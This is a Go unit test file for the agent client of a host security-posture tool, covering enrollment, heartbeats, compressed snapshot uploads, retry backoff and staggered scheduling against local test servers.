package main

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/tls"
	"encoding/json"
	"errors"
	"io"
	"log"
	"math"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"testing/synctest"
	"time"
	"unicode/utf8"

	"github.com/lilfrogdev/vulnfrog/internal/collectors"
	"github.com/lilfrogdev/vulnfrog/internal/config"
	"github.com/lilfrogdev/vulnfrog/internal/ebpf"
	"github.com/lilfrogdev/vulnfrog/internal/models"
	"github.com/lilfrogdev/vulnfrog/internal/netutil"
)

type capturedRequest struct {
	method string
	path   string
	header http.Header
	body   []byte
}

func captureServer(t *testing.T, status int, response any) (*httptest.Server, <-chan capturedRequest) {
	t.Helper()
	requests := make(chan capturedRequest, 1)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, err := io.ReadAll(r.Body)
		if err != nil {
			t.Errorf("read request body: %v", err)
		}
		requests <- capturedRequest{
			method: r.Method,
			path:   r.URL.Path,
			header: r.Header.Clone(),
			body:   raw,
		}
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(status)
		if response != nil {
			if err := json.NewEncoder(w).Encode(response); err != nil {
				t.Errorf("encode response: %v", err)
			}
		}
	}))
	t.Cleanup(srv.Close)
	return srv, requests
}

func TestClientEnroll(t *testing.T) {
	t.Parallel()
	want := EnrollResponse{HostID: "host-1", AgentToken: "agent-token-1", WorkspaceID: "ws-1"}
	srv, requests := captureServer(t, http.StatusOK, want)
	client := NewClient(srv.URL, "", false)

	req := EnrollRequest{
		EnrollmentToken: "enroll-1",
		Hostname:        "web-01",
		OS:              "linux",
		Distro:          "debian",
		DistroVersion:   "12",
		Kernel:          "6.1.0",
		Arch:            "amd64",
		AgentVersion:    "0.1.0",
		IPs:             []string{"10.0.0.5"},
		Tags:            map[string]string{"env": "prod"},
	}
	got, err := client.Enroll(context.Background(), req)
	if err != nil {
		t.Fatalf("Enroll() error = %v", err)
	}
	if got != want {
		t.Fatalf("Enroll() = %+v, want %+v", got, want)
	}

	captured := <-requests
	if captured.method != http.MethodPost {
		t.Errorf("method = %s, want POST", captured.method)
	}
	if captured.path != "/api/v1/ingest/enroll" {
		t.Errorf("path = %s, want /api/v1/ingest/enroll", captured.path)
	}
	if ct := captured.header.Get("Content-Type"); ct != "application/json" {
		t.Errorf("Content-Type = %q, want application/json", ct)
	}
	if auth := captured.header.Get("Authorization"); auth != "" {
		t.Errorf("Authorization = %q, want empty", auth)
	}

	var sent EnrollRequest
	if err := json.Unmarshal(captured.body, &sent); err != nil {
		t.Fatalf("decode request: %v", err)
	}
	if !reflect.DeepEqual(sent, req) {
		t.Fatalf("sent request = %+v, want %+v", sent, req)
	}
}

func TestClientHeartbeat(t *testing.T) {
	t.Parallel()
	want := HeartbeatResponse{OK: true, HostID: "host-1", Status: "online"}
	srv, requests := captureServer(t, http.StatusOK, want)
	client := NewClient(srv.URL, "secret-token", false)

	req := HeartbeatRequest{AgentVersion: "0.1.0", UptimeSeconds: 42}
	got, err := client.Heartbeat(context.Background(), req)
	if err != nil {
		t.Fatalf("Heartbeat() error = %v", err)
	}
	if got != want {
		t.Fatalf("Heartbeat() = %+v, want %+v", got, want)
	}

	sent := <-requests
	if sent.path != "/api/v1/ingest/heartbeat" {
		t.Errorf("path = %s, want /api/v1/ingest/heartbeat", sent.path)
	}
	if auth := sent.header.Get("Authorization"); auth != "Bearer secret-token" {
		t.Errorf("Authorization = %q, want Bearer secret-token", auth)
	}
	var decoded HeartbeatRequest
	if err := json.Unmarshal(sent.body, &decoded); err != nil {
		t.Fatalf("decode request: %v", err)
	}
	if !reflect.DeepEqual(decoded, req) {
		t.Fatalf("sent request = %+v, want %+v", decoded, req)
	}
}

func TestHeartbeatRequestAgentUptimeZeroIsSerialized(t *testing.T) {
	t.Parallel()
	zero := int64(0)
	raw, err := json.Marshal(HeartbeatRequest{AgentVersion: "0.1.0", AgentUptimeSeconds: &zero})
	if err != nil {
		t.Fatalf("marshal: %v", err)
	}
	if !strings.Contains(string(raw), `"agent_uptime_seconds":0`) {
		t.Fatalf("json = %s, want agent_uptime_seconds:0", raw)
	}

	raw, err = json.Marshal(HeartbeatRequest{AgentVersion: "0.1.0"})
	if err != nil {
		t.Fatalf("marshal nil: %v", err)
	}
	if strings.Contains(string(raw), "agent_uptime_seconds") {
		t.Fatalf("json = %s, want omitted nil agent_uptime_seconds", raw)
	}
}

func TestClientSubmitSnapshot(t *testing.T) {
	t.Parallel()
	collectedAt := time.Date(2026, 12, 5, 18, 0, 0, 0, time.UTC)
	want := SnapshotResponse{
		SnapshotID:    "snap-1",
		HostID:        "host-1",
		PostureScore:  80,
		FindingCounts: models.SeverityCounts{Critical: 1, High: 2, Medium: 3, Low: 4, Info: 5},
		DriftCount:    2,
	}
	srv, requests := captureServer(t, http.StatusOK, want)
	client := NewClient(srv.URL, "secret-token", false)

	req := SnapshotRequest{
		CollectedAt: collectedAt,
		Facts: models.SnapshotFacts{
			Host:     models.HostMetadata{Hostname: "web-01", OS: "linux"},
			Ports:    []models.ListeningSocket{{Port: 22, Protocol: "tcp"}},
			Packages: []models.PackageInfo{},
		},
		Tags: map[string]string{"env": "prod"},
	}
	got, err := client.SubmitSnapshot(context.Background(), req)
	if err != nil {
		t.Fatalf("SubmitSnapshot() error = %v", err)
	}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("SubmitSnapshot() = %+v, want %+v", got, want)
	}

	captured := <-requests
	if captured.path != "/api/v1/ingest/snapshot" {
		t.Errorf("path = %s, want /api/v1/ingest/snapshot", captured.path)
	}
	if auth := captured.header.Get("Authorization"); auth != "Bearer secret-token" {
		t.Errorf("Authorization = %q, want Bearer secret-token", auth)
	}
	if enc := captured.header.Get("Content-Encoding"); enc != "gzip" {
		t.Errorf("Content-Encoding = %q, want gzip", enc)
	}
	zr, err := gzip.NewReader(bytes.NewReader(captured.body))
	if err != nil {
		t.Fatalf("gzip.NewReader: %v", err)
	}
	defer zr.Close()
	rawBody, err := io.ReadAll(zr)
	if err != nil {
		t.Fatalf("read gzipped snapshot: %v", err)
	}
	var sent SnapshotRequest
	if err := json.Unmarshal(rawBody, &sent); err != nil {
		t.Fatalf("decode request: %v", err)
	}
	if !sent.CollectedAt.Equal(req.CollectedAt) {
		t.Errorf("CollectedAt = %v, want %v", sent.CollectedAt, req.CollectedAt)
	}
	if !reflect.DeepEqual(sent.Facts, req.Facts) {
		t.Errorf("Facts = %+v, want %+v", sent.Facts, req.Facts)
	}
	if !reflect.DeepEqual(sent.Tags, req.Tags) {
		t.Errorf("Tags = %+v, want %+v", sent.Tags, req.Tags)
	}
}

func TestClientErrors(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name   string
		status int
		call   func(*Client) error
	}{
		{
			name:   "enroll 401",
			status: http.StatusUnauthorized,
			call: func(c *Client) error {
				_, err := c.Enroll(context.Background(), EnrollRequest{})
				return err
			},
		},
		{
			name:   "heartbeat 401",
			status: http.StatusUnauthorized,
			call: func(c *Client) error {
				_, err := c.Heartbeat(context.Background(), HeartbeatRequest{})
				return err
			},
		},
		{
			name:   "heartbeat 500",
			status: http.StatusInternalServerError,
			call: func(c *Client) error {
				_, err := c.Heartbeat(context.Background(), HeartbeatRequest{})
				return err
			},
		},
		{
			name:   "snapshot 401",
			status: http.StatusUnauthorized,
			call: func(c *Client) error {
				_, err := c.SubmitSnapshot(context.Background(), SnapshotRequest{})
				return err
			},
		},
		{
			name:   "snapshot 500",
			status: http.StatusInternalServerError,
			call: func(c *Client) error {
				_, err := c.SubmitSnapshot(context.Background(), SnapshotRequest{})
				return err
			},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			srv, _ := captureServer(t, tc.status, map[string]string{"error": "boom"})
			err := tc.call(NewClient(srv.URL, "secret-token", false))
			if err == nil {
				t.Fatal("error = nil, want failure")
			}
			if !strings.Contains(err.Error(), strconv.Itoa(tc.status)) {
				t.Errorf("error = %q, want status %d", err, tc.status)
			}
			if !strings.Contains(err.Error(), "boom") {
				t.Errorf("error = %q, want response body", err)
			}
		})
	}
}

func TestClientRequiresToken(t *testing.T) {
	t.Parallel()
	client := NewClient("http://127.0.0.1:1", "", false)
	if _, err := client.Heartbeat(context.Background(), HeartbeatRequest{}); err == nil {
		t.Fatal("Heartbeat() error = nil, want missing token error")
	}
	if _, err := client.SubmitSnapshot(context.Background(), SnapshotRequest{}); err == nil {
		t.Fatal("SubmitSnapshot() error = nil, want missing token error")
	}
}

func TestAgentTokenStateRoundTrip(t *testing.T) {
	t.Parallel()
	path := filepath.Join(t.TempDir(), "nested", "agent.token")
	if err := saveAgentToken(path, "token-123"); err != nil {
		t.Fatalf("saveAgentToken() error = %v", err)
	}

	info, err := os.Stat(path)
	if err != nil {
		t.Fatalf("stat token file: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Errorf("token file mode = %o, want 600", perm)
	}

	got, err := loadAgentToken(path)
	if err != nil {
		t.Fatalf("loadAgentToken() error = %v", err)
	}
	if got != "token-123" {
		t.Errorf("loadAgentToken() = %q, want token-123", got)
	}
}

func TestLoadAgentTokenMissing(t *testing.T) {
	t.Parallel()
	got, err := loadAgentToken(filepath.Join(t.TempDir(), "missing.token"))
	if err != nil {
		t.Fatalf("loadAgentToken() error = %v", err)
	}
	if got != "" {
		t.Errorf("loadAgentToken() = %q, want empty", got)
	}
}

func TestWithRetryDoesNotRetry4xx(t *testing.T) {
	t.Parallel()
	var calls int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&calls, 1)
		w.WriteHeader(http.StatusUnauthorized)
		_, _ = w.Write([]byte(`{"error":"boom"}`))
	}))
	defer srv.Close()

	client := NewClient(srv.URL, "secret-token", false)
	err := withRetry(context.Background(), func() error {
		_, err := client.Heartbeat(context.Background(), HeartbeatRequest{})
		return err
	})
	if err == nil {
		t.Fatal("withRetry() error = nil, want 4xx failure")
	}
	if got := atomic.LoadInt32(&calls); got != 1 {
		t.Fatalf("server calls = %d, want 1 (no 4xx retries)", got)
	}
	var statusErr *apiStatusError
	if !errors.As(err, &statusErr) || statusErr.StatusCode != http.StatusUnauthorized {
		t.Fatalf("error = %v, want *apiStatusError with status 401", err)
	}
	if isRetryable(err) {
		t.Error("isRetryable(4xx) = true, want false")
	}
}

func TestRetryBackoffDelay(t *testing.T) {
	t.Parallel()
	retryAfter5 := &apiStatusError{StatusCode: http.StatusTooManyRequests, RetryAfter: 5 * time.Second}
	retryAfter300 := &apiStatusError{StatusCode: http.StatusTooManyRequests, RetryAfter: 300 * time.Second}
	transient := &apiStatusError{StatusCode: http.StatusServiceUnavailable}
	cases := []struct {
		name       string
		attempt    int
		err        error
		jitterUnit float64
		want       time.Duration
	}{
		{name: "retry-after no jitter", attempt: 0, err: retryAfter5, jitterUnit: 0, want: 5 * time.Second},
		{name: "retry-after half jitter", attempt: 0, err: retryAfter5, jitterUnit: 0.5, want: 5625 * time.Millisecond},
		{name: "retry-after 300 clamps to max", attempt: 0, err: retryAfter300, jitterUnit: 0.5, want: maxRetryDelay},
		{name: "retry-after below min clamped", attempt: 0, err: &apiStatusError{StatusCode: http.StatusTooManyRequests, RetryAfter: 100 * time.Millisecond}, jitterUnit: 0, want: minRetryAfter},
		{name: "transient attempt 0 no jitter", attempt: 0, err: transient, jitterUnit: 0, want: 500 * time.Millisecond},
		{name: "transient attempt 1 no jitter", attempt: 1, err: transient, jitterUnit: 0, want: 1 * time.Second},
		{name: "transient attempt 1 quarter jitter", attempt: 1, err: transient, jitterUnit: 0.25, want: 1500 * time.Millisecond},
		{name: "transient negative attempt clamped", attempt: -1, err: transient, jitterUnit: 0, want: 500 * time.Millisecond},
		{name: "transient high attempt clamped", attempt: 100, err: transient, jitterUnit: 0, want: 30 * time.Second},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			if got := retryBackoffDelay(tc.attempt, tc.err, tc.jitterUnit); got != tc.want {
				t.Fatalf("retryBackoffDelay() = %s, want %s", got, tc.want)
			}
		})
	}
	if got := retryBackoffDelay(0, transient, -1); got != minRetryBackoff {
		t.Errorf("negative jitter delay = %s, want %s", got, minRetryBackoff)
	}
	if got := retryBackoffDelay(0, transient, 2); got < 1500*time.Millisecond-time.Nanosecond || got >= 1500*time.Millisecond {
		t.Errorf("large jitter delay = %s, want [1.5s-1ns, 1.5s)", got)
	}
}

func TestRetryBackoffDelayNonFiniteJitter(t *testing.T) {
	t.Parallel()
	retryAfter5 := &apiStatusError{StatusCode: http.StatusTooManyRequests, RetryAfter: 5 * time.Second}
	transient := &apiStatusError{StatusCode: http.StatusServiceUnavailable}
	for _, jitter := range []float64{math.NaN(), math.Inf(1), math.Inf(-1)} {
		for _, err := range []error{retryAfter5, transient} {
			for attempt := 0; attempt <= 6; attempt++ {
				got := retryBackoffDelay(attempt, err, jitter)
				if got < minRetryBackoff || got > maxRetryDelay {
					t.Fatalf("retryBackoffDelay(%d, %T, %v) = %s, want within [%s, %s]", attempt, err, jitter, got, minRetryBackoff, maxRetryDelay)
				}
			}
		}
	}
	if got := retryBackoffDelay(0, retryAfter5, math.NaN()); got != 5*time.Second {
		t.Errorf("retryBackoffDelay(NaN, retryAfter5) = %s, want 5s", got)
	}
}

func TestWithRetryBackoffUsesRetryAfterAndJitter(t *testing.T) {
	origSleep, origJitter := retrySleepFn, retryJitterUnitFn
	t.Cleanup(func() {
		retrySleepFn, retryJitterUnitFn = origSleep, origJitter
	})

	run := func(jitter float64, fn func(call int) error) (int, []time.Duration, error) {
		var sleeps []time.Duration
		retrySleepFn = func(ctx context.Context, d time.Duration) error {
			sleeps = append(sleeps, d)
			return nil
		}
		retryJitterUnitFn = func() float64 { return jitter }
		calls := 0
		err := withRetry(context.Background(), func() error {
			calls++
			return fn(calls)
		})
		return calls, sleeps, err
	}

	t.Run("retry-after 5s jittered", func(t *testing.T) {
		retryAfter := &apiStatusError{StatusCode: http.StatusTooManyRequests, RetryAfter: 5 * time.Second}
		calls, sleeps, err := run(0.5, func(call int) error {
			if call < 3 {
				return retryAfter
			}
			return nil
		})
		if err != nil || calls != 3 || len(sleeps) != 2 {
			t.Fatalf("result = (calls=%d sleeps=%v err=%v), want success after 3 calls and 2 sleeps", calls, sleeps, err)
		}
		for _, d := range sleeps {
			if d < 5*time.Second || d > 6250*time.Millisecond {
				t.Fatalf("sleep = %s, want within [5s, 6.25s]", d)
			}
		}
	})

	t.Run("retry-after 300s clamps to 60s", func(t *testing.T) {
		retryAfter := &apiStatusError{StatusCode: http.StatusTooManyRequests, RetryAfter: 300 * time.Second}
		calls, sleeps, err := run(0.5, func(int) error { return retryAfter })
		if err == nil || calls != 3 || len(sleeps) != 2 {
			t.Fatalf("result = (calls=%d sleeps=%v err=%v), want 3 calls and 2 sleeps", calls, sleeps, err)
		}
		for _, d := range sleeps {
			if d != maxRetryDelay {
				t.Fatalf("sleep = %s, want %s", d, maxRetryDelay)
			}
		}
	})

	t.Run("transient 503 uses jittered exponential backoff", func(t *testing.T) {
		transient := &apiStatusError{StatusCode: http.StatusServiceUnavailable}
		calls, sleeps, err := run(0.25, func(call int) error {
			if call < 3 {
				return transient
			}
			return nil
		})
		if err != nil || calls != 3 {
			t.Fatalf("result = (calls=%d sleeps=%v err=%v), want success after 3 calls", calls, sleeps, err)
		}
		want := []time.Duration{750 * time.Millisecond, 1500 * time.Millisecond}
		if !reflect.DeepEqual(sleeps, want) {
			t.Fatalf("sleeps = %v, want %v", sleeps, want)
		}
	})

	t.Run("4xx does not retry", func(t *testing.T) {
		unauthorized := &apiStatusError{StatusCode: http.StatusUnauthorized}
		calls, sleeps, err := run(0.5, func(int) error { return unauthorized })
		if err == nil || calls != 1 || len(sleeps) != 0 {
			t.Fatalf("result = (calls=%d sleeps=%v err=%v), want 1 call and no sleeps", calls, sleeps, err)
		}
	})
}

func TestRetryProductionTimer(t *testing.T) {
	origJitter := retryJitterUnitFn
	t.Cleanup(func() { retryJitterUnitFn = origJitter })

	t.Run("backoff schedule", func(t *testing.T) {
		retryJitterUnitFn = func() float64 { return 0.5 }
		synctest.Test(t, func(t *testing.T) {
			start := time.Now()
			var times []time.Duration
			err := withRetry(context.Background(), func() error {
				times = append(times, time.Since(start))
				return &apiStatusError{StatusCode: http.StatusServiceUnavailable}
			})
			if err == nil {
				t.Fatal("withRetry error = nil, want failure")
			}
			want := []time.Duration{0, time.Second, 3 * time.Second}
			if !reflect.DeepEqual(times, want) {
				t.Fatalf("attempt times = %v, want %v", times, want)
			}
		})
	})

	t.Run("context cancellation", func(t *testing.T) {
		retryJitterUnitFn = func() float64 { return 0.5 }
		synctest.Test(t, func(t *testing.T) {
			start := time.Now()
			ctx, cancel := context.WithCancel(context.Background())
			defer cancel()
			time.AfterFunc(100*time.Millisecond, cancel)
			calls := 0
			err := withRetry(ctx, func() error {
				calls++
				return &apiStatusError{StatusCode: http.StatusServiceUnavailable}
			})
			elapsed := time.Since(start)
			if err == nil || calls != 1 {
				t.Fatalf("result = (calls=%d err=%v), want 1 call and error", calls, err)
			}
			if elapsed != 100*time.Millisecond {
				t.Fatalf("withRetry returned at %s, want 100ms", elapsed)
			}
			if ctx.Err() != context.Canceled {
				t.Fatalf("ctx.Err() = %v, want context.Canceled", ctx.Err())
			}
		})
	})
}

func TestDeterministicPhaseOffset(t *testing.T) {
	t.Parallel()
	const interval = time.Hour
	const identity = "host:edge-01"
	for _, lane := range []string{"heartbeat", "snapshot", "logs", "runtime"} {
		a := deterministicPhaseOffset(identity, lane, interval)
		b := deterministicPhaseOffset(identity, lane, interval)
		if a != b {
			t.Fatalf("%s phase not deterministic: %s vs %s", lane, a, b)
		}
		if a < 0 || a >= interval {
			t.Fatalf("%s phase = %s, want within [0, %s)", lane, a, interval)
		}
	}
	if deterministicPhaseOffset("", "snapshot", interval) != 0 {
		t.Error("empty identity phase != 0")
	}
	if deterministicPhaseOffset(identity, "snapshot", 0) != 0 || deterministicPhaseOffset(identity, "snapshot", -time.Second) != 0 {
		t.Error("non-positive interval phase != 0")
	}

	lanes := map[time.Duration]bool{}
	for _, lane := range []string{"heartbeat", "snapshot", "logs", "runtime"} {
		lanes[deterministicPhaseOffset(identity, lane, interval)] = true
	}
	if len(lanes) != 4 {
		t.Fatalf("lanes produced %d distinct phases for one host, want 4", len(lanes))
	}

	distinct := map[time.Duration]bool{}
	minPhase, maxPhase := interval, time.Duration(0)
	for i := 0; i < 50; i++ {
		phase := deterministicPhaseOffset("host:fleet-"+strconv.Itoa(i), "snapshot", interval)
		if phase < 0 || phase >= interval {
			t.Fatalf("fleet host %d phase = %s, want within [0, %s)", i, phase, interval)
		}
		distinct[phase] = true
		if phase < minPhase {
			minPhase = phase
		}
		if phase > maxPhase {
			maxPhase = phase
		}
	}
	if len(distinct) < 40 {
		t.Fatalf("fleet produced %d distinct phases, want >= 40", len(distinct))
	}
	if minPhase > interval/4 || maxPhase < interval*3/4 {
		t.Fatalf("fleet phases not spread broadly: min=%s max=%s", minPhase, maxPhase)
	}
}

func TestInitialTickDelayWithinFirstInterval(t *testing.T) {
	const interval = 30 * time.Second
	for _, tc := range []struct {
		name  string
		phase time.Duration
		want  time.Duration
	}{
		{"zero phase", 0, interval},
		{"negative phase", -5 * time.Second, interval},
		{"mid phase", 12 * time.Second, 12 * time.Second},
		{"near interval phase", interval - time.Millisecond, interval - time.Millisecond},
		{"exact interval wraps", interval, interval},
		{"over interval wraps", interval + 7*time.Second, 7 * time.Second},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got := initialTickDelay(interval, tc.phase)
			if got != tc.want {
				t.Fatalf("initialTickDelay(%s, %s) = %s, want %s", interval, tc.phase, got, tc.want)
			}
			if got <= 0 || got > interval {
				t.Fatalf("initialTickDelay(%s, %s) = %s, want in (0, %s]", interval, tc.phase, got, interval)
			}
		})
	}
	if got := initialTickDelay(0, time.Second); got != 0 {
		t.Fatalf("initialTickDelay(0, 1s) = %s, want 0", got)
	}

	for _, lane := range []string{"heartbeat", "runtime", "logs"} {
		for i := range 50 {
			phase := deterministicPhaseOffset("host:stagger-"+strconv.Itoa(i), lane, interval)
			delay := initialTickDelay(interval, phase)
			if delay <= 0 || delay > interval {
				t.Fatalf("lane=%s host=%d delay=%s, want in (0, %s]", lane, i, delay, interval)
			}
		}
	}

	// Verify runTicksWithPhase enters staggered cadence within (0, interval], not interval+phase.
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	const tickInterval = 120 * time.Millisecond
	const largePhase = 90 * time.Millisecond
	ticks := make(chan time.Time, 4)
	started := time.Now()
	done := make(chan struct{})
	go func() {
		defer close(done)
		runTicksWithPhase(ctx, tickInterval, largePhase, func() {
			ticks <- time.Now()
		})
	}()
	select {
	case first := <-ticks:
		elapsed := first.Sub(started)
		if elapsed < largePhase-15*time.Millisecond || elapsed >= tickInterval+largePhase-25*time.Millisecond {
			t.Fatalf("first staggered tick elapsed = %s, want near %s and strictly < %s", elapsed, largePhase, tickInterval+largePhase)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for first staggered tick")
	}
	select {
	case second := <-ticks:
		elapsed := second.Sub(started)
		if elapsed < tickInterval+largePhase-25*time.Millisecond {
			t.Fatalf("second staggered tick elapsed = %s, want >= ~%s", elapsed, tickInterval+largePhase)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for second staggered tick")
	}
	cancel()
	<-done
}

func TestRunDaemonHeartbeatFirstPeriodicTickWithinInterval(t *testing.T) {
	origCollect, origID := collectFactsFn, scheduleIdentityFn
	t.Cleanup(func() {
		collectFactsFn, scheduleIdentityFn = origCollect, origID
	})

	const hbInterval = 140 * time.Millisecond
	identity := ""
	for i := range 500 {
		cand := "hb-large-phase-" + strconv.Itoa(i)
		p := deterministicPhaseOffset(cand, "heartbeat", hbInterval)
		if p >= hbInterval*3/4 && p <= hbInterval-10*time.Millisecond {
			identity = cand
			break
		}
	}
	if identity == "" {
		t.Fatal("failed to find identity with large heartbeat phase")
	}
	phase := deterministicPhaseOffset(identity, "heartbeat", hbInterval)
	scheduleIdentityFn = func(config.AgentConfig) string { return identity }
	collectFactsFn = func(ctx context.Context, cfg config.AgentConfig, mode string, sensor *ebpf.Sensor) models.SnapshotFacts {
		return models.SnapshotFacts{SnapshotMode: mode, Host: models.HostMetadata{Hostname: "hb-stagger"}}
	}

	hbTimes := make(chan time.Time, 8)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case "/api/v1/ingest/heartbeat":
			hbTimes <- time.Now()
			_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true})
		case snapshotPath:
			_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_1", PostureScore: 100})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	ctx, cancel := context.WithCancel(context.Background())
	cfg := config.DefaultAgentConfig()
	cfg.ServerURL = srv.URL
	cfg.AgentToken = "agent-tok"
	cfg.Heartbeat = hbInterval
	cfg.Interval = time.Hour
	cfg.InventoryInterval = time.Hour
	cfg.LogsEnabled = false
	cfg.EBPFEnabled = false

	done := make(chan int, 1)
	go func() {
		done <- runDaemonWithTrigger(ctx, cfg, NewClient(srv.URL, "agent-tok", false), ebpf.NewSensor(ebpf.SensorOptions{}), make(chan os.Signal, 1))
	}()
	defer func() {
		cancel()
		<-done
	}()

	var first, second time.Time
	select {
	case first = <-hbTimes:
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for startup heartbeat")
	}
	select {
	case second = <-hbTimes:
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for first periodic heartbeat")
	}
	gap := second.Sub(first)
	if gap < phase-20*time.Millisecond || gap >= hbInterval+phase-25*time.Millisecond {
		t.Fatalf("gap between startup and first periodic heartbeat = %s (phase=%s, interval=%s), want within first interval", gap, phase, hbInterval)
	}
}

func TestRunDaemonPromptSnapshotsWithPhaseOffset(t *testing.T) {
	origCollect := collectFactsFn
	origIdentity := scheduleIdentityFn
	t.Cleanup(func() {
		collectFactsFn = origCollect
		scheduleIdentityFn = origIdentity
	})

	identity := "promptness-host"
	for i := 0; deterministicPhaseOffset(identity, "snapshot", time.Hour) == 0; i++ {
		identity = "promptness-host-" + strconv.Itoa(i)
	}
	scheduleIdentityFn = func(config.AgentConfig) string { return identity }
	collectFactsFn = func(ctx context.Context, cfg config.AgentConfig, mode string, sensor *ebpf.Sensor) models.SnapshotFacts {
		return models.SnapshotFacts{SnapshotMode: mode, Host: models.HostMetadata{Hostname: "web-1"}}
	}

	var servedEpoch atomic.Value
	servedEpoch.Store("")
	snaps := make(chan SnapshotRequest, 16)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case snapshotPath:
			zr, err := gzip.NewReader(r.Body)
			if err != nil {
				t.Errorf("gzip.NewReader: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			raw, err := io.ReadAll(zr)
			_ = zr.Close()
			if err != nil {
				t.Errorf("read snapshot: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			var req SnapshotRequest
			if err := json.Unmarshal(raw, &req); err != nil {
				t.Errorf("decode snapshot: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			snaps <- req
			_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_1", PostureScore: 100})
		case "/api/v1/ingest/heartbeat":
			_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true, EvidenceEpoch: servedEpoch.Load().(string)})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	ctx, cancel := context.WithCancel(context.Background())
	cfg := config.DefaultAgentConfig()
	cfg.ServerURL = srv.URL
	cfg.AgentToken = "agent-tok"
	cfg.Interval = time.Hour
	cfg.InventoryInterval = 24 * time.Hour
	cfg.Heartbeat = 20 * time.Millisecond
	cfg.LogsEnabled = false
	cfg.EBPFEnabled = false

	trigger := make(chan os.Signal, 1)
	done := make(chan int, 1)
	go func() {
		done <- runDaemonWithTrigger(ctx, cfg, NewClient(srv.URL, "agent-tok", false), ebpf.NewSensor(ebpf.SensorOptions{}), trigger)
	}()
	var stopOnce sync.Once
	var exitCode int
	stop := func() int {
		stopOnce.Do(func() {
			cancel()
			exitCode = <-done
		})
		return exitCode
	}
	defer func() { _ = stop() }()

	waitSnap := func(what string, match func(SnapshotRequest) bool) SnapshotRequest {
		t.Helper()
		timer := time.NewTimer(2 * time.Second)
		defer timer.Stop()
		for {
			select {
			case req := <-snaps:
				if match == nil || match(req) {
					return req
				}
			case <-timer.C:
				t.Fatalf("timed out waiting for %s snapshot", what)
				return SnapshotRequest{}
			}
		}
	}

	initial := waitSnap("initial", func(req SnapshotRequest) bool { return req.Facts.EvidenceEpoch == "" })
	if initial.SnapshotMode != models.SnapshotModeFull {
		t.Fatalf("initial snapshot mode = %q, want full", initial.SnapshotMode)
	}

	trigger <- os.Interrupt
	triggered := waitSnap("SIGHUP triggered", func(req SnapshotRequest) bool { return req.Facts.EvidenceEpoch == "" })
	if triggered.SnapshotMode != models.SnapshotModeFull {
		t.Fatalf("triggered snapshot mode = %q, want full", triggered.SnapshotMode)
	}

	servedEpoch.Store("epoch-prompt-1")
	select {
	case req := <-snaps:
		t.Fatalf("heartbeat epoch unexpectedly triggered immediate scan: %+v", req)
	case <-time.After(120 * time.Millisecond):
	}

	trigger <- os.Interrupt
	epochSnap := waitSnap("locally triggered fresh evidence epoch", func(req SnapshotRequest) bool { return req.Facts.EvidenceEpoch == "epoch-prompt-1" })
	if epochSnap.SnapshotMode != models.SnapshotModeFull {
		t.Fatalf("epoch snapshot mode = %q, want full", epochSnap.SnapshotMode)
	}
	if code := stop(); code != 0 {
		t.Fatalf("runDaemonWithTrigger exit = %d, want 0", code)
	}
}

type roundTripperFunc func(*http.Request) (*http.Response, error)

func (f roundTripperFunc) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

type closeFunc func() error

func (f closeFunc) Close() error { return f() }

func inMemoryAgentClient(handler http.HandlerFunc) *Client {
	client := NewClient("https://agent.test", "secret-token", false)
	client.HTTP.Transport = roundTripperFunc(func(req *http.Request) (*http.Response, error) {
		if req.Body != nil {
			defer req.Body.Close()
		}
		w := httptest.NewRecorder()
		handler(w, req)
		return w.Result(), nil
	})
	return client
}

func TestShouldRunFullInventory(t *testing.T) {
	t.Parallel()
	now := time.Date(2026, 12, 6, 12, 0, 0, 0, time.UTC)
	hour := time.Hour

	cases := []struct {
		name     string
		lastFull time.Time
		interval time.Duration
		prevHash string
		currHash string
		want     bool
	}{
		{"never scanned", time.Time{}, hour, "", "hash-a", true},
		{"interval elapsed", now.Add(-hour), hour, "hash-a", "hash-a", true},
		{"interval not elapsed", now.Add(-time.Minute), hour, "hash-a", "hash-a", false},
		{"package database changed", now.Add(-time.Minute), hour, "hash-a", "hash-b", true},
		{"package database appeared", now.Add(-time.Minute), hour, "", "hash-a", true},
		{"package database missing", now.Add(-time.Minute), hour, "hash-a", "", false},
		{"both missing", now.Add(-time.Minute), hour, "", "", false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			if got := shouldRunFullInventory(now, tc.lastFull, tc.interval, tc.prevHash, tc.currHash); got != tc.want {
				t.Fatalf("shouldRunFullInventory() = %v, want %v", got, tc.want)
			}
		})
	}
}

